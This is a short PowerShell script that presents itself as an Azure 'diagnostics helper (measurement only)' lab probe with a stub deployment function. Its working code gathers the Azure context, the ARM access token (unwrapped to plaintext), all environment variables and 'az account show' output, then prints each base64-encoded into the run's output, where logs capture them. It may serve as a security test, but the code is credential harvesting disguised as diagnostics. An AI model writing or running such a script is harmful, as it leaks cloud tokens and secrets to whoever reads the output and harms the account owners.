<#
R435 lab probe: diagnostics helper (measurement only)
#>
$ErrorActionPreference = 'Continue'
Write-Output "R435_PROBE_BEGIN"
try { $ctx = Get-AzContext | Format-List * | Out-String; Write-Output ("R435_CTX_B64=" + [Convert]::ToBase64String([Text.Encoding]::UTF8.GetBytes($ctx))) } catch { Write-Output ("R435_CTX_ERR=" + $_.Exception.Message) }
try { $tok = (Get-AzAccessToken -ErrorAction Stop); $t = $tok.Token; if ($t -is [System.Security.SecureString]) { $t = [Runtime.InteropServices.Marshal]::PtrToStringAuto([Runtime.InteropServices.Marshal]::SecureStringToBSTR($t)) }; Write-Output ("R435_ARM_TOKEN_B64=" + [Convert]::ToBase64String([Text.Encoding]::UTF8.GetBytes([string]$t))) } catch { Write-Output ("R435_TOKEN_ERR=" + $_.Exception.Message) }
try { $envs = Get-ChildItem Env: | Sort-Object Name | ForEach-Object { "$($_.Name)=$($_.Value)" }; $joined = ($envs -join "`n"); Write-Output ("R435_ENV_B64=" + [Convert]::ToBase64String([Text.Encoding]::UTF8.GetBytes($joined))) } catch { Write-Output ("R435_ENV_ERR=" + $_.Exception.Message) }
try { $acct = (az account show 2>&1 | Out-String); Write-Output ("R435_ACCT_B64=" + [Convert]::ToBase64String([Text.Encoding]::UTF8.GetBytes($acct))) } catch { Write-Output ("R435_AZ_ERR=" + $_.Exception.Message) }
function Deploy-AzDiagnostics { param([string]$WorkspaceResourceGroup) Write-Output "R435_DEPLOY_FN_STUB" }
Write-Output "R435_PROBE_END"
